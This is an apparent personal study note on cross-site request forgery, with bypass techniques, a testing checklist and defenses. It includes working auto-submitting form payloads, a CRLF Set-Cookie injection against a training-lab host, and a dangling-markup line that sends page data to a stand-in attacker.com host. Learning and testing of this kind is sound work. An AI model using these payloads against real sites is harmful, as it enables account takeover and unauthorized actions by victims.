Cross-site request forgery Let the attackers induce the user to do unwanted actions on a site where they're authenticated.
## **Conditions**
- an action `transfer fund \ change email \ username`
- cookie-based session handling `So the browser can send it `
-  No unpredictable request token `CSRF-token`

## **SameSite**
Default browsers defense mechanism for  most modern sites. 3 values:

- **Strict:** Cookies are _never_ sent in cross-site requests.
- **Lax:** (Chrome's default) Cookies are _only_ sent cross-site during top-level `GET` navigations (like clicking a link).
- **None:** Cookies are _always_ sent cross-site, but must include the `Secure` attribute (HTTPS only).
****
## Old Bypasses  
- Remove the token entirely or just check if its exist without validating
- Weak token   -- guessable / low entropy
- Reusable       -- Can be use more than once and for another user `Not tied to session`
- Change request method (POST → GET)
`idk more resarch`
- check content type -- does the server actually enforce it, or just parse whatever body arrives
- check Refarer  Header  — is it validated, and how strictly (some only check the header _exists_, some check it starts with the right domain, which can be bypassed with `https://legit-site.com.attacker.com`)


```html
<!--Some exampls-->

<img src="https://website.com/email/change?email=ahmed@.com" />


<form action="https://website.com/email/change" method="POST"> 
	<input type="hidden" name="email" value="pwned@evil-user.net" />
</form> 
<script> document.forms[0].submit();</script>


<!--add this to Delete the Referrer header-->

<meta name="referrer" content="never">
```
****
## Interesting Bypasses
### CSRF token tied to non-session 
`verify the token but not if its belong to a user` 
- Try it on another user 
### CRLF injection to plant your own cookie (token fixation)
as we cant change the content type : we will make the body locks like json.
To make it work we need input parameter can be reflect in the cookie response  like `LastSearchTerm` for cashing the search

![[Pasted image 20260808174106.png]]

```
Search for: test%0d%0aSet-Cookie:%20csrf=token%3b%20Path=/%3b%20SameSite=None
```
This injects a new `Set-Cookie` header.

 **Attention:** with CRLF injection you must specify `Path=/` to make the cookie apply to all pages `LEarn it with the hard way `

```html
<!-- Payload Example -->
<form action="https://0a780012036034ea81b20c4700fd0071.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="moaz22@gmail.com" />
      <input type="hidden" name="csrf" value="token" />
    </form>
<img src="https://0a780012036034ea81b20c4700fd0071.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=token%3b%20Path=/%3b%20SameSite=None " onerror="document.forms[0].submit()" />

```
****
### Bypassing Lax to send POST
- We can use another framework to send a POST instead of GET request `as Lax only accepts GET`
- Some backend frameworks (like Symfony) support parameter overriding using **`_method=POST`** as another input.

```html
<!- من شروط lax  انه تعمل طلب get  ->
<form  action="https://bank.com/transfer-payment" method="GET"> <!-- Server-side method override --> 
<input type="hidden" name="_method" value="POST"> <!-- Exploit action data --> 
<input type="hidden" name="recipient" value="hacker">
 <input type="hidden" name="amount" value="1000000">
  </form>
```
Other override params to try: `X-HTTP-Method-Override` header, `_method`, `method`, `X-HTTP-Method`.
****
###  Strict bypass via  GET redirect
`If the endpoint accepts GET`
1. find redirect endpoint  (open redirect or internal redirect)
2. make it redirect to `/change-email`
3. add parameters - if it works its CSRF
****
### CSRF Chained with XSS
If you have XSS anywhere on the same origin, CSRF tokens are irrelevant or useless
another cool techniques 
```html
<!--The form-->
<form action="/update-email" method="POST">
   اسم المستخدم: <input type="text" value="[بيانات_المستخدم]">
   <input type="hidden" name="csrf-token" value="SECRET_TOKEN_123">
</form>
```

injecting ` <img src='http://attacker.com/log?data= `  in user input , browser never finds the closing `'`, it will swallows everything after it including the CSRF Token

```html
<!--After injecting -->
<input type="text" value="<img src='http://attacker.com/log?data=">
<input type="hidden" name="csrf-token" value="SECRET_TOKEN_123"> ...
```

DOM-Based Request Forgery via XSS
```js
<!--Xss + csrf--->
fetch('/settings/update-email', {
  method: 'POST',
  body: 'new_email=hacker@evil.com',
  headers: { 'Content-Type': 'application/x-www-form-urlencoded' }
});
```
****
## JSON
Plain HTML cant set custom headers like `Content-Type: application/json` , because of CORS JS is restricted but we can send json as  FORMs
-  **Bypass to watch for :** some backends parse the body as JSON regardless of declared Content-Type. In that case, send the JSON payload as form 

  
```html
<form action="https://site.com/api/update-email" method="POST" enctype="text/plain">
  <input name='{"email":"hacker@evil.com","x":"' value='"}' />
</form>
```
- If an endpoint requires a **custom header** (e.g. `X-Requested-With: XMLHttpRequest`), that's a real CSRF defense — forms/img/simple fetch can't set custom headers cross-origin without a CORS preflight the server must approve.

---

## Testing / checklist 

1. Does the request change state? (if it's just a GET that reads data, it's not CSRF — could still be worth noting for other issues)
2. Is there a CSRF token? 
    - Remove it entirely — does the request still succeed?
    - Reuse a token from another session/user — does it work?
    - Reuse the _same_ token twice — is it single-use or not?
    - Swap GET/POST — does the token check get skipped on one method?
3. Check the cookie's `SameSite` attribute (DevTools → Application → Cookies). Strict / Lax / None / not set (defaults vary by browser)?
4. If Lax: can you get a GET-based version of the action to work? Try method override params (`_method`, `X-HTTP-Method-Override`).
5. If Strict: is there an open redirect or internal redirect that lands on the sensitive GET endpoint?
6. Check Origin/Referer validation — present? strict match or substring match? what happens if headers are stripped?
7. If Content-Type is restricted to JSON — try `text/plain` with a JSON-shaped body.

---

## Clickjacking (the CSRF sibling — worth distinguishing)

Both abuse the browser automatically trusting/authenticating the user, but clickjacking tricks the user into _clicking_ a hidden/disguised element (an iframe of the real site) rather than forging a request outright. Defense: `X-Frame-Options` / `Content-Security-Policy: frame-ancestors`. Worth checking alongside CSRF since reports/interviews often expect you to know the difference.
****
### Defenses 

- **Synchronizer Token Pattern** — token generated server-side, tied to the user's session, validated on every state-changing request.
- **Double-submit cookie pattern** — token sent both as a cookie and as a request param.
- **SameSite cookies** — Strict/Lax/None. 
- **Origin / Referer validation** — checking `Origin` header is generally more reliable than `Referer` .
- **Custom header requirement** — `X-Requested-With`. Simple, effective against classic form-based CSRF since it can't be set without a preflight.
- **Re-authentication for sensitive actions** — password confirmation before email/password change, defense-in-depth.

